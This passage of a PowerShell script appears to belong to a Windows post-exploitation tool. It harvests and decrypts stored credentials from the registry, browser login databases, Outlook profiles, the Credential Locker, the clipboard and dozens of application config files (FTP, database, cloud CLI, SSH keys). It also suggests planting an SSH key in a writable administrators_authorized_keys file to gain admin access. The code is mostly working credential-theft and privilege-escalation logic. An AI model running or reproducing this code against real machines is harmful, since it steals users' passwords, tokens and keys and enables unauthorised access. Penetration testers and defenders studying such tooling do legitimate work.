  foreach ($s in @(Get-ChildItem -LiteralPath "$hr\Software\Martin Prikryl\WinSCP 2\Sessions" -ErrorAction SilentlyContinue)) {
    $p = Get-ItemProperty -LiteralPath $s.PSPath; if ($p.Password) { Hi 'PuTTY and WinSCP sessions' "WinSCP session $($s.PSChildName) of the user ${hn}: $($p.UserName)@$($p.HostName), $(WinScpShow $p.HostName $p.UserName $p.Password (Reg "$hr\Software\Martin Prikryl\WinSCP 2\Configuration\Security" 'UseMasterPassword'))" }
  }
  foreach ($s in @(Get-ChildItem -LiteralPath "$hr\Software\FTPWare\COREFTP\Sites" -ErrorAction SilentlyContinue)) {
    $p = Get-ItemProperty -LiteralPath $s.PSPath; if (-not $p.PW) { continue }
    $pw = ''; if ($Full) { $pw = CoreFtpDec $p.PW }
    if ($pw) { Hi 'Saved client password' "CoreFTP site $($p.Host):$($p.Port) of the user ${hn}: user $($p.User), password $pw" }
  }
  foreach ($s in @(Get-ChildItem -LiteralPath "$hr\Software\HeidiSQL\Servers" -ErrorAction SilentlyContinue)) {
    $p = Get-ItemProperty -LiteralPath $s.PSPath; if (-not $p.Password) { continue }
    $pw = HeidiDec $p.Password; if ($pw) { Hi 'Saved client password' "HeidiSQL server $($s.PSChildName) ($($p.Host)) of the user ${hn}: user $($p.User), password $pw" }
  }
  foreach ($s in @(Get-ChildItem -LiteralPath "$hr\Software\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue)) { Mid "RDP was used to $($s.PSChildName) as $((Get-ItemProperty -LiteralPath $s.PSPath).UsernameHint) by the user $hn" }
  $mr = Get-ItemProperty -LiteralPath "$hr\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU" -ErrorAction SilentlyContinue
  if ($mr) { foreach ($v in @($mr.PSObject.Properties | Where-Object { $_.Name -match '^[a-z]$' })) { $c = "$($v.Value)" -replace '\\1$', ''; if ($c -match $SECRX) { Mid "Run box history of the user ${hn}: $c" } else { Det "Run box history of the user ${hn}: $c" } } }
  foreach ($s in @(Get-ChildItem -LiteralPath "$hr\Network" -ErrorAction SilentlyContinue)) { $p = Get-ItemProperty -LiteralPath $s.PSPath; Mid "mapped network drive of the user ${hn}: $($s.PSChildName): -> $($p.RemotePath)$(if ($p.UserName) { " as $($p.UserName)" })" }
  HiveShares $hr $hn
}
if ($AdminFull) {
  $hload = @{}; foreach ($h in @(Get-ChildItem -LiteralPath 'Registry::HKEY_USERS' -ErrorAction SilentlyContinue)) { $hload[$h.PSChildName] = 1 }
  $hoff = @()
  foreach ($h in @(Get-ChildItem -LiteralPath 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList' -ErrorAction SilentlyContinue)) {
    $hsid = $h.PSChildName; if ($hsid -notmatch '^S-1-5-21-' -or $hsid -eq $MySid) { continue }
    $hp = "$((Get-ItemProperty -LiteralPath $h.PSPath).ProfileImagePath)"; $hn = $hp -replace '^.*\\', ''
    if ($hload.ContainsKey($hsid)) { HiveLoot "Registry::HKEY_USERS\$hsid" $hn } elseif (Test-Path -LiteralPath "$hp\NTUSER.DAT") { $hoff += "$hn ($hp\NTUSER.DAT)" }
  }
  if ($hoff.Count) { Mid "the registry hive of $($hoff.Count) other users is not loaded (they are not logged on): $((Cap $hoff 8) -join ', '). Their PuTTY, WinSCP, RDP, Run box and mapped drive entries show after: reg load HKU\wc <that NTUSER.DAT>, reg query HKU\wc\Software\SimonTatham\PuTTY\Sessions /s (and the other keys), reg unload HKU\wc" }
}
# OpenVPN GUI keeps the saved password of a profile under DPAPI of this user: Unprotect only reads it
foreach ($s in @(Get-ChildItem -LiteralPath 'HKCU:\Software\OpenVPN-GUI\configs')) {
  $p = Get-ItemProperty -LiteralPath $s.PSPath; if (-not $p.'auth-data') { continue }
  $pw = $null
  try { Add-Type -AssemblyName System.Security; $e = [byte[]]$p.entropy; $e = $e[0..($e.Length - 2)]; $pw = [Text.Encoding]::Unicode.GetString([Security.Cryptography.ProtectedData]::Unprotect([byte[]]$p.'auth-data', $e, 'CurrentUser')) } catch { $pw = $null }
  if ($pw) { Hi 'OpenVPN saved password' "OpenVPN profile $($s.PSChildName): saved password $pw" } else { Mid "OpenVPN profile $($s.PSChildName) has a saved password (DPAPI of this user, it did not decrypt in this shell)" }
}
# the generic search of the registry for the word password, as reg.exe does it (key names, value names and data), 60 seconds per hive.
# HKLM of Server 2025 takes 12 to 18 seconds on an idle lab VM and passed 20 on a busy one: the limit leaves room for a slow host.
# Only REG_SZ values whose name is a secret word and whose data is not a number, a GUID, a path or a resource string are kept
$REGNOISE = '(?i)^(\d+|0x[0-9a-f]+|\{[0-9a-f-]+\}|[a-z]:\\.*|\\\\.*|%[a-z]+%.*|@.*|.*\.(dll|exe|sys|mui|ocx|cpl)(,-?\d+)?|true|false|yes|no)$'
$rn = 0
foreach ($h in 'HKCU', 'HKLM') {
  $ro = RunCapped "$WIN\System32\reg.exe" "query $h /f password /t REG_SZ /s" 60
  if ($null -eq $ro) { NotRead "the registry search of $h for the word password ($(if ($OutDir) { 'stopped at 60 seconds' } else { 'no folder for its output' }))" "reg query $h /f password /t REG_SZ /s"; continue }
  $key = ''
  foreach ($l in $ro) {
    if ($l -match '^HKEY_') { $key = $l; continue }
    if ($l -notmatch '^\s{4}(.+?)\s{4}REG_SZ\s{4}(.*)$') { continue }
    $n = $matches[1]; $d = $matches[2].Trim()
    if ($n -notmatch '(?i)pass|pwd|secret|cred' -or -not $d -or $d -match $REGNOISE -or $key -match '(?i)\\Winlogon$') { continue }
    $rn++; $t = "registry value $key\${n}: $(Cut $d 120)"
    if ($rn -le 8) { Mid $t } else { Det "[+] $t" }
  }
}
if ($rn -gt 8) { Inf "$($rn - 8) more registry values with a secret word: in the lists file" }

# files that programs leave in a profile
$spots = @(
  @("$U\AppData\Roaming\mRemoteNG\confCons.xml*", 'mRemoteNG connections (the passwords are AES with the master password, default mR3m)', 1, 'mRemoteNG'),
  @("$U\AppData\Roaming\FileZilla\sitemanager.xml", 'FileZilla saved sites (the password is base64)', 1, 'FileZilla saved sites'),
  @("$U\AppData\Roaming\FileZilla\recentservers.xml", 'FileZilla recent servers (the password is base64)', 1, 'FileZilla saved sites'),
  @("$U\AppData\Local\Microsoft\Remote Desktop Connection Manager\RDCMan.settings", 'RDCMan settings: they name the .rdg files with DPAPI passwords', 0),
  @("$U\Documents\SuperPuTTY\Sessions.xml", 'SuperPuTTY sessions', 0),
  @("$U\AppData\Roaming\MobaXterm\MobaXterm.ini", 'MobaXterm saved sessions and passwords', 0),
  @("$U\Documents\MobaXterm\MobaXterm.ini", 'MobaXterm saved sessions and passwords', 0),
  @("$U\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_*\LocalState\plum.sqlite", 'Sticky Notes database (strings shows the notes)', 0),
  @("$U\AppData\Roaming\Microsoft\Sticky Notes\StickyNotes.snt", 'Sticky Notes file', 0),
  @("$U\AppData\Roaming\Mozilla\Firefox\Profiles\*\logins.json", 'Firefox saved logins (Kali: python3 ~/Tools/firefox_decrypt.py <copy of the profile folder>, it needs key4.db too)', 0, '', 'python3 ~/Tools/firefox_decrypt.py <copy of the profile folder> on Kali'),
  @("$U\AppData\Roaming\Thunderbird\Profiles\*\logins.json", 'Thunderbird saved mail logins (Kali: python3 ~/Tools/firefox_decrypt.py <copy of the profile folder>, it needs key4.db too)', 0, '', 'python3 ~/Tools/firefox_decrypt.py <copy of the profile folder> on Kali'),
  @("$U\AppData\Roaming\WinSCP.ini", 'WinSCP settings file', 0), @("$U\Documents\WinSCP.ini", 'WinSCP settings file', 0),
  @("$U\AppData\Roaming\GHISLER\wcx_ftp.ini", 'Total Commander FTP sites (the password values are a weak encoding)', 1, 'Saved client password'),
  @("$U\AppData\Roaming\TTYPlus\mtputty.xml", 'MTPuTTY saved sessions (user names, and passwords when the user saved them)', 1, 'Saved client password'),
  @("$U\AppData\Roaming\DBeaverData\workspace*\General\.dbeaver\credentials-config.json", 'DBeaver saved database logins (AES with a key every install shares)', 1, 'Saved client password'),
  @("$U\.dbeaver4\General\.dbeaver-data-sources.xml", 'DBeaver saved database logins (old format)', 1, 'Saved client password'),
  @("$U\.dbvis\config*\dbvis.xml", 'DbVisualizer saved database logins (the passwords are under a key every install shares)', 0),
  @("$U\.squirrel-sql\SQLAliases*.xml", 'SQuirreL SQL saved database logins (clear text)', 1, 'Saved client password'),
  @("$U\.3T\robo-3t\*\robo3t.json", 'Robo 3T saved MongoDB logins', 0), @("$U\.config\robomongo\*\robomongo.json", 'Robomongo saved MongoDB logins', 0),
  @("$U\AppData\Roaming\Microsoft\SQL Server Management Studio\*\UserSettings.xml", 'SSMS settings: server names, logins and saved passwords (DPAPI of that user)', 0),
  @("$U\AppData\Roaming\Microsoft\SQL Server Management Studio\*\SqlStudio.bin", 'SSMS saved logins (old format, DPAPI of that user)', 0),
  @("$U\AppData\Roaming\Microsoft\Microsoft SQL Server\*\Tools\Shell\SqlStudio.bin", 'SSMS saved logins (old format, DPAPI of that user)', 0),
  @("$U\AppData\Roaming\.purple\accounts.xml", 'Pidgin chat accounts (the passwords are clear text)', 1, 'Saved client password'),
  @("$U\AppData\Roaming\rclone\rclone.conf", 'rclone remotes (a pass value is hidden with a key every rclone shares, a token is clear text)', 1, 'Cloud and dev CLI files'),
  @("$U\.config\rclone\rclone.conf", 'rclone remotes (a pass value is hidden with a key every rclone shares, a token is clear text)', 1, 'Cloud and dev CLI files'),
  @("$U\AppData\Roaming\Composer\auth.json", 'Composer logins and tokens', 1, 'Cloud and dev CLI files'), @("$U\.m2\settings.xml", 'Maven settings: repository logins', 1, 'Cloud and dev CLI files'),
  @("$U\.m2\settings-security.xml", 'Maven master password (it opens the passwords of settings.xml)', 1, 'Cloud and dev CLI files'),
  @("$U\.npmrc", 'npm registry token', 1, 'Cloud and dev CLI files'), @("$U\.pypirc", 'PyPI logins', 1, 'Cloud and dev CLI files'),
  @("$U\AppData\Roaming\NuGet\NuGet.Config", 'NuGet sources (a ClearTextPassword value is a login)', 0),
  @("$U\AppData\Roaming\Cyberduck\Bookmarks\*.duck", 'Cyberduck bookmarks: hosts and user names (their passwords are in Credential Manager, read above)', 0),
  @("$SD\FTP Navigator\Ftplist.txt", 'FTP Navigator saved sites (weak password encoding)', 0),
  @("$U\AppData\Roaming\Slack\storage\slack-workspaces", 'Slack workspaces of the user (the session cookie sits next to it in Cookies)', 0),
  @("$U\.aws\credentials", 'AWS access keys', 1, 'Cloud and dev CLI files'), @("$U\.azure\*.json", 'Azure CLI tokens', 0), @("$U\.kube\config", 'Kubernetes client config', 0),
  @("$U\.docker\config.json", 'Docker registry logins', 0), @("$U\.git-credentials", 'git credentials in clear text', 1, 'Cloud and dev CLI files'),
  @("$U\_netrc", 'netrc logins', 1, 'Cloud and dev CLI files'), @("$U\.netrc", 'netrc logins', 1, 'Cloud and dev CLI files'), @("$U\AppData\Roaming\postgresql\pgpass.conf", 'PostgreSQL passwords', 1, 'Cloud and dev CLI files'),
  @("$U\AppData\Roaming\KeePass\KeePass.config.xml", 'KeePass settings: they name the last opened database', 0),
  @("$U\AppData\Roaming\Subversion\auth\svn.simple\*", 'Subversion stored logins', 0),
  @("$U\AppData\Local\Packages\*\LocalState\rootfs\root\.bash_history", 'WSL root shell history', 1, 'WSL files'),
  @("$U\AppData\Local\Packages\*\LocalState\rootfs\etc\shadow", 'WSL shadow file', 1, 'WSL files'),
  @("$env:ProgramFiles\FileZilla Server\FileZilla Server.xml", 'FileZilla Server users and password hashes', 1, 'FileZilla Server'),
  @("${env:ProgramFiles(x86)}\FileZilla Server\FileZilla Server.xml", 'FileZilla Server users and password hashes', 1, 'FileZilla Server'),
  @("$env:ProgramData\filezilla-server\*.xml", 'FileZilla Server settings', 0),
  @("$env:ProgramFiles\Microsoft SQL Server\*\MSSQL\Log\ERRORLOG*", 'SQL Server error log: a failed login shows what was typed as the user name, sometimes a password', 0),
  @("$U\AppData\Roaming\PortableKanban\PortableKanban.*", 'PortableKanban data: the user passwords are stored with a fixed DES key (EDB 49409)', 1, 'PortableKanban'),
  @("$env:ProgramFiles\Splunk*\etc\auth\splunk.secret", 'Splunk secret: it decrypts the passwords in the Splunk .conf files (splunksecrets)', 1, 'Splunk secret'),
  @("$env:ProgramFiles\Splunk*\etc\passwd", 'Splunk user hashes', 1, 'Splunk secret'),
  @("${env:ProgramFiles(x86)}\hMailServer\Bin\hMailServer.ini", 'hMailServer ini: database password (Blowfish, fixed key) and admin hash', 1, 'hMailServer'),
  @("$env:ProgramFiles\hMailServer\Bin\hMailServer.ini", 'hMailServer ini: database password and admin hash', 1, 'hMailServer'),
  @("$env:ProgramFiles\NSClient++\nsclient.ini", 'NSClient++ ini: web password, and external scripts run as SYSTEM', 1, 'NSClient++'),
  @("$env:ProgramData\Paessler\PRTG Network Monitor\PRTG Configuration*", 'PRTG configuration: the old one and the .bak hold a clear text password', 1, 'PRTG configuration'),
  @("$env:ProgramData\PY_Software\Argus Surveillance DVR\DVRParams.ini", 'Argus DVR parameters: weak password encoding', 1, 'Argus DVR'),
  @("$env:ProgramData\ssh\administrators_authorized_keys", 'OpenSSH keys that log in as an administrator', 0),
  @("$env:ProgramData\McAfee\*\SiteList.xml", 'McAfee SiteList.xml: repository passwords under a fixed key (python3 ~/Tools/mcafee_sitelist_pwd_decrypt.py <password>)', 1, 'McAfee SiteList.xml'),
  @("$env:ProgramFiles\McAfee\Common Framework\SiteList.xml", 'McAfee SiteList.xml: repository passwords under a fixed key (python3 ~/Tools/mcafee_sitelist_pwd_decrypt.py <password>)', 1, 'McAfee SiteList.xml'),
  @("${env:ProgramFiles(x86)}\McAfee\Common Framework\SiteList.xml", 'McAfee SiteList.xml: repository passwords under a fixed key (python3 ~/Tools/mcafee_sitelist_pwd_decrypt.py <password>)', 1, 'McAfee SiteList.xml'),
  @("$env:ProgramFiles\Openfire\embedded-db\openfire.script", 'Openfire embedded database: OFUSER rows and the passwordKey property', 1, 'Openfire'),
  @("${env:ProgramFiles(x86)}\Openfire\embedded-db\openfire.script", 'Openfire embedded database: OFUSER rows and the passwordKey property', 1, 'Openfire'),
  @("$env:ProgramFiles\Openfire\conf\openfire.xml", 'Openfire config: admin console port and bind address (a plugin upload runs as the Openfire service)', 0),
  @("${env:ProgramFiles(x86)}\Openfire\conf\openfire.xml", 'Openfire config: admin console port and bind address (a plugin upload runs as the Openfire service)', 0),
  @("$U\AppData\Roaming\gcloud\credentials.db", 'gcloud credentials', 1, 'Cloud and dev CLI files'), @("$U\AppData\Roaming\gcloud\legacy_credentials\*\*", 'gcloud legacy credentials', 1, 'Cloud and dev CLI files'),
  @("$U\AppData\Roaming\gcloud\access_tokens.db", 'gcloud access tokens', 1, 'Cloud and dev CLI files'),
  @("$env:ProgramData\JetBrains\TeamCity\system\changes\*", 'TeamCity retained remote-run patches: removed passwords and keys live on in them', 1, 'TeamCity'),
  @("$env:ProgramFiles\VelociraptorServer\server.config.yaml", 'Velociraptor server config: a CA.private_key in it mints an API client certificate', 1, 'Velociraptor'),
  @("$env:ProgramFiles\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config", 'SSRS config: the report server database connection (DPAPI, machine key)', 0),
  @("$env:ProgramFiles\Microsoft SQL Server\MSRS*\Reporting Services\ReportServer\rsreportserver.config", 'SSRS config: the report server database connection (DPAPI, machine key)', 0),
  @("$U\.ssh\*", 'SSH folder', 0)
)
# the lines of a small text file that hold a login: a value in a password, secret, token or key field, a login in a URL, a netrc or
# pgpass line. A database or another binary file gives no lines
$SPOTRX = '(?i)<(password|passwd|pass|pwd|secret|token|api_?key|ClearTextPassword|master)[^>]*>[^<]+<|(pass(word|wd)?|pwd|secret|token|_auth(Token)?|api_?key|aws_secret_access_key|aws_access_key_id|private_key)["'']?\s*[:=]\s*["'']?[^\s"'']|^\s*machine\s+\S+\s+login\s|://[^/:@\s]+:[^/:@\s]+@|^[^:#\s]+:(\d+|\*):[^:\s]+:[^:\s]+:\S'
function SpotLines($p) {
  $f = Get-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue
  if (-not $f -or $f.Length -gt 2mb -or $f.Name -match '(?i)\.(db|bin|sqlite|snt|dat|exe|dll|script)$|^(shadow|passwd)$') { return }
  $h = @(Get-Content -LiteralPath $p -Encoding Byte -TotalCount 2 -ErrorAction SilentlyContinue)
  if ($h.Count -eq 2 -and $h[0] -eq 0x53 -and $h[1] -eq 0x51) { return }
  @(Sel $p $SPOTRX | Select-Object -First 6 | ForEach-Object { Cut $_.Line.Trim() 200 })
}
foreach ($sp in $spots) {
  $grp = @{}; $gord = @()
  foreach ($f in @(Files $sp[0])) {
    if ($f.Length -eq 0 -or $f.Name -match '(?i)^known_hosts|\.pub$') { continue }
    $own = Owner $f.FullName; $rd = Readable $f.FullName
    if ($f.FullName -like "$SD\Users\*\.ssh\*") {
      if ($rd -and (Sel $f.FullName 'PRIVATE KEY-----' -Quiet)) { if ($own -ne $env:USERNAME) { Hi 'SSH private key' "SSH private key of $own that you can read: $($f.FullName)" } else { Mid "SSH private key of this user: $($f.FullName)" } }
      elseif ($f.Name -match '^(config|authorized_keys)$') { Det "$($f.FullName)" }
      continue
    }
    # one line per owner and kind: a browser with 12 profiles is one finding
    $k = "$own|$rd"; if (-not $grp.ContainsKey($k)) { $grp[$k] = @(); $gord += $k }; $grp[$k] += $f.FullName
  }
  foreach ($k in $gord) {
    $own, $rd = $k.Split('|'); $rd = ($rd -eq 'True'); $fs = @($grp[$k])
    $t = "$($sp[1]): $($fs[0])$(if ($fs.Count -gt 1) { "  (and $($fs.Count - 1) more of $(if ($own) { $own } else { 'the same kind' }))" })$(if (-not $rd) { '  (no read access)' })"
    # a file this run can open says what is in it; the file is named as before when it holds no saved password or the mode allows no call
    $lo = @(); if ($rd) { foreach ($x in $fs) { $lo += @(LootFile $x $own) } }
    if ($lo.Count) { $lo }
    elseif ($rd -and $sp[2] -and $own -ne $env:USERNAME) { Hi ($sp[3]) $t } elseif ($rd) { Mid $t } else { Det $t }
    # a text file with logins is named with what it holds: its lines with a password, token or key (the first three files of the kind)
    if ($rd -and -not $lo.Count) { $nx = 0; foreach ($x in $fs) { $sl = @(SpotLines $x); if ($sl.Count) { $nx++; if ($nx -gt 3) { break }; if ($fs.Count -gt 1) { Ind "${x}:" }; Ind $sl } } }
    if ($rd -and $sp.Count -gt 4) { $nw = $sp[1] -replace ' \(.*$', ''; if ($own) { $nw = "$nw of $own" }; Need $nw $sp[4] }
    # the .rdg files that the RDCMan settings name sit anywhere on the disk
    if ($rd -and $sp[0] -like '*RDCMan.settings') { foreach ($x in $fs) { foreach ($m in [regex]::Matches([string]::Join(' ', @(Get-Content -LiteralPath $x)), '(?i)<item>([^<]+\.rdg)</item>')) { $rg = $m.Groups[1].Value; if (Test-Path -LiteralPath $rg) { $r2 = @(LootFile $rg $own); if ($r2.Count) { $r2 } else { Mid "RDCMan connection file named in ${x}: $rg" } } } } }
  }
}
# saved logins of the Chromium browsers. A password is AES-GCM under a key that sits in the file Local State, wrapped with DPAPI of the user:
# the profile of the account this shell runs as opens here, in an interactive logon. A profile of another user is named with what opens it
$BROW = @(@('Chrome', "$U\AppData\Local\Google\Chrome\User Data"), @('Edge', "$U\AppData\Local\Microsoft\Edge\User Data"), @('Brave', "$U\AppData\Local\BraveSoftware\Brave-Browser\User Data"),
  @('Chromium', "$U\AppData\Local\Chromium\User Data"), @('Vivaldi', "$U\AppData\Local\Vivaldi\User Data"), @('Opera', "$U\AppData\Roaming\Opera Software\Opera*"))
foreach ($bw in $BROW) {
  foreach ($f in @(Files @("$($bw[1])\*\Login Data", "$($bw[1])\Login Data"))) {
    if ($f.Length -eq 0) { continue }
    $own = Owner $f.FullName; $pdir = Split-Path -Parent $f.FullName
    $lab = "$($bw[0]) saved logins$(if ($own) { " of $own" }) (profile $(Split-Path -Leaf $pdir))"
    if (-not (Readable $f.FullName)) { Det "${lab}: $($f.FullName)  (no read access)"; continue }
    if (-not $Full) { Mid "${lab}: $($f.FullName)  (not opened: ConstrainedLanguage allows no call that reads it. From a FullLanguage shell as that user wincheck prints the passwords)"; Need $lab 'wincheck again from a FullLanguage shell as that user'; continue }
    $key = $null
    if ($own -eq $env:USERNAME) { foreach ($ls in "$pdir\Local State", "$(Split-Path -Parent $pdir)\Local State") { if (Test-Path -LiteralPath $ls) { $key = ChromeKey $ls; break } } }
    $rows = @(ChromeLogins $f.FullName $key)
    $okr = @($rows | Where-Object { $_ -match '^ok\t' } | ForEach-Object { $x = "$_".Split("`t"); "$(Cut $x[1] 90) | $($x[2]) | $($x[3])" })
    $nv = @($rows | Where-Object { $_ -match '^v20\t' }).Count; $nc = @($rows | Where-Object { $_ -match '^closed\t' }).Count
    if ($okr.Count) { Hi 'Browser saved login' "${lab}: $($okr.Count) opened (site | user | password):"; IndCap $okr 12 }
    if ($nc) { Mid "${lab}: $nc saved passwords in $($f.FullName), not opened: $(DpWhy $own)"; DpNeed $lab $own }
    if ($nv) { Mid "${lab}: $nv saved passwords are bound to the browser program itself (prefix v20, Chrome and Edge 127 and newer): not opened by this script" }
    if (-not $rows.Count) { Det "${lab}: $($f.FullName) holds no saved password" }
  }
}
if (-not $AdminFull) { $w = CanWrite "$env:ProgramData\ssh\administrators_authorized_keys"; if ((Test-Path "$env:ProgramData\ssh") -and $w) { Hi 'administrators_authorized_keys' "you can write $env:ProgramData\ssh\administrators_authorized_keys ($w): add your public key and ssh in as an administrator" } }
$sc = "$env:ProgramData\ssh\sshd_config"; if (Test-Path $sc) { Inf "OpenSSH server config:"; Ind (Cap @(Get-Content $sc | Where-Object { $_ -match '^\s*(PasswordAuthentication|PubkeyAuthentication|AllowUsers|AllowGroups|DenyUsers|Match|AuthorizedKeysFile|Port)\b' }) 8) }
# DPAPI master keys, one folder per user SID: with that user's password, or as that user, they open every DPAPI blob of the user
foreach ($d in @(Get-ChildItem -Path "$U\AppData\Roaming\Microsoft\Protect\S-1-5-*" -Force | Where-Object { $_.PSIsContainer })) { Det "DPAPI master keys: $($d.FullName) (owner $(Owner $d.FullName))" }
# Credential Locker (UWP PasswordVault): the saved web and app passwords of this user, readable in the user's own session.
# The type is looked up at run time, so PowerShell 2 still parses the script
if ($Full -and [int]"$($cv.CurrentBuildNumber)" -ge 9200) {
  $vlt = $null; $verr = ''
  try { $ty = [Type]::GetType('Windows.Security.Credentials.PasswordVault, Windows.Security.Credentials, ContentType=WindowsRuntime'); $vlt = @(([Activator]::CreateInstance($ty)).RetrieveAll()) } catch { $verr = "$($_.Exception.Message)" }
  if ($vlt) { foreach ($c in $vlt) { try { $c.RetrievePassword() } catch { }; Hi 'Windows Vault' "Credential Locker (PasswordVault): $($c.Resource) user $($c.UserName) password $($c.Password)" } }
  elseif ($verr -and $verr -notmatch '(?i)element not found|0x80070490') { NotRead 'the Credential Locker (UWP PasswordVault) of this user' 'it opens only in the desktop session of the user: RDP in, or a RunasCs.exe -l 2 shell, and run wincheck there' }
}
# the text on the clipboard of this desktop session (session 0 has no clipboard)
if ($script:Sess -ne 0 -and $Full) {
  $cb = RunCapped "$PSHOME\powershell.exe" '-NoProfile -Sta -Command "Add-Type -AssemblyName System.Windows.Forms; [Windows.Forms.Clipboard]::GetText()"' 10
  $ct = (@($cb) -join ' ').Trim(); if ($ct) { Mid "clipboard text: $(Cut $ct 120)" }
}
# SCCM client: Software Center installs run as SYSTEM, and the cache keeps the installers and their scripts
if (Test-Path -LiteralPath "$WIN\CCM\SCClient.exe") {
  Mid "SCCM client is installed ($WIN\CCM\SCClient.exe): its installs run as SYSTEM, and many installers load a DLL from a folder a user may write (DLL sideloading)"
  $cc = @(Get-ChildItem -LiteralPath "$WIN\ccmcache" -Force | Where-Object { $_.PSIsContainer }); if ($cc.Count) { Mid "SCCM cache you can read: $WIN\ccmcache ($($cc.Count) packages); installers and scripts there may hold credentials" }
  if (Test-Path -LiteralPath "$WIN\CCM\Logs") { Det "SCCM logs: $WIN\CCM\Logs" }
  # the network access account: the client keeps its user name and password in WMI, under DPAPI of the machine
  if ($AdminFull) { $naa = @(Get-WmiObject -Namespace 'root\ccm\policy\Machine\ActualConfig' -Class CCM_NetworkAccessAccount -ErrorAction SilentlyContinue); if ($naa.Count) { Mid "SCCM network access account: $($naa.Count) stored on this client (DPAPI of the machine). As admin: SharpDPAPI.exe SCCM prints its user name and password, a domain account"; Need 'the SCCM network access account' 'SharpDPAPI.exe SCCM (as admin)' } }
}
# browser history and bookmarks of every profile: the sites and intranet hosts a user visited (the saved logins are read above)
$bh = @(Files @("$U\AppData\Local\Google\Chrome\User Data\*\History", "$U\AppData\Local\Microsoft\Edge\User Data\*\History", "$U\AppData\Roaming\Mozilla\Firefox\Profiles\*\places.sqlite"))
foreach ($f in $bh) { Det "browser history: $($f.FullName) (owner $(Owner $f.FullName)$(if (-not (Readable $f.FullName)) { ', no read access' }))" }
$bmh = @()
foreach ($f in @(Files @("$U\AppData\Local\Google\Chrome\User Data\*\Bookmarks", "$U\AppData\Local\Microsoft\Edge\User Data\*\Bookmarks"))) {
  if (-not (Readable $f.FullName)) { continue }
  foreach ($l in @(Sel $f.FullName '"url":\s*"(https?|ftp)://[^"/]+' | Select-Object -First 400)) { if ("$($l.Line)" -match '"url":\s*"((?:https?|ftp)://[^"/]+)') { $bmh += $matches[1].ToLower() } }
}
$bmh = @($bmh | Select-Object -Unique | Where-Object { $_ -notmatch '(?i)(microsoft|bing|google|msn|live|office|windows|youtube|facebook|twitter|linkedin|github|wikipedia|amazon|mozilla)\.' })
if ($bmh.Count) { Inf "browser bookmarks, sites outside the well known ones: $((Cap $bmh 15) -join ', ')" }
# addresses typed in Internet Explorer or in Explorer, and the files Office opened last: hosts and shares a scan may not have shown
$tu = @(); foreach ($k in 'HKCU:\Software\Microsoft\Internet Explorer\TypedURLs', 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths') { $tpv = Get-ItemProperty -LiteralPath $k -ErrorAction SilentlyContinue; if ($tpv) { $tu += @($tpv.PSObject.Properties | Where-Object { $_.Name -match '^url\d+$' } | ForEach-Object { "$($_.Value)" }) } }
$tu = @($tu | Where-Object { $_ -and $_ -notmatch '(?i)go\.microsoft\.com|^about:|msn\.com|bing\.com' } | Select-Object -Unique)
if ($tu.Count) { Inf "addresses typed in Internet Explorer or Explorer: $((Cap $tu 12) -join ', ')" }
$om = @(); foreach ($k in @(Get-Item -Path 'HKCU:\Software\Microsoft\Office\*\*\File MRU', 'HKCU:\Software\Microsoft\Office\*\*\User MRU\*\File MRU' -ErrorAction SilentlyContinue)) { $tpv = Get-ItemProperty -LiteralPath $k.PSPath -ErrorAction SilentlyContinue; if ($tpv) { $om += @($tpv.PSObject.Properties | Where-Object { $_.Name -match '^Item \d+$' } | ForEach-Object { "$($_.Value)" -replace '^\[.*\]\*', '' }) } }
$om = @($om | Where-Object { $_ } | Select-Object -Unique)
if ($om.Count) { $omu = @($om -match '^\\\\'); if ($omu.Count) { Inf "Office files this user opened from a share: $((Cap $omu 8) -join ', ')" }; Det "Office recent files: $((Cap $om 30) -join ', ')" }
# attachments that Outlook opened are kept in a cache folder of the profile
$oa = @(Files "$U\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\*\*")
if ($oa.Count) { Mid "$($oa.Count) mail attachments that Outlook opened are still on the disk: $(Split-Path -Parent $oa[0].FullName)  (newest: $((Cap @($oa | Sort-Object LastWriteTime -Descending | ForEach-Object { $_.Name }) 6) -join ', '))" }
# Outlook keeps the password of an IMAP, POP3, SMTP or HTTP mail account in its profile key, one byte and then a DPAPI blob of the user
# a text value that Outlook keeps as bytes (UTF-16). Casts only, so it reads in ConstrainedLanguage too
function RegTxt($v) { if ($v -isnot [byte[]]) { return "$v" }; $s = ''; for ($i = 0; $i -lt $v.Length - 1; $i += 2) { if ($v[$i + 1] -eq 0 -and $v[$i] -ge 32) { $s += [char]$v[$i] } }; $s }
# (a path with a wildcard gives the keys that fit it, not their subkeys: the last \* names the account keys)
foreach ($ok in @(Get-Item -Path 'HKCU:\Software\Microsoft\Office\*\Outlook\Profiles\*\9375CFF0413111d3B88A00104B2A6676\*', 'HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Windows Messaging Subsystem\Profiles\*\9375CFF0413111d3B88A00104B2A6676\*' -ErrorAction SilentlyContinue)) {
  $p = Get-ItemProperty -LiteralPath $ok.PSPath -ErrorAction SilentlyContinue; if (-not $p) { continue }
  foreach ($v in @($p.PSObject.Properties | Where-Object { $_.Name -match '(?i)^(IMAP|POP3|SMTP|HTTP) Password$' -and $_.Value -is [byte[]] })) {
    $pfx = $v.Name -replace '(?i) Password$', ''; $bv = [byte[]]$v.Value; $pw = ''
    if ($Full -and $bv.Length -gt 20) { $bb = New-Object byte[] ($bv.Length - 1); [Array]::Copy($bv, 1, $bb, 0, $bb.Length); $pw = TxtOf (Dpapi $bb $null) }
    $acc = "Outlook mail account $(RegTxt $p.Email) ($pfx server $(RegTxt $p."$pfx Server"), user $(RegTxt $p."$pfx User"))"
    if ($pw) { Hi 'Saved client password' "${acc}: password $pw" } else { Mid "${acc}: a saved password under DPAPI, not opened: $(if ($Full) { DpWhy '' } else { 'ConstrainedLanguage allows no call that opens it' })"; DpNeed $acc '' }
  }
}
$dp = @(Files @("$U\AppData\Roaming\Microsoft\Credentials\*", "$U\AppData\Local\Microsoft\Credentials\*"))
if ($dp.Count) {
  $dpo = @($dp | ForEach-Object { Owner $_.FullName } | Sort-Object -Unique); $dpx = @($dpo | Where-Object { $_ -and $_ -ne $env:USERNAME })
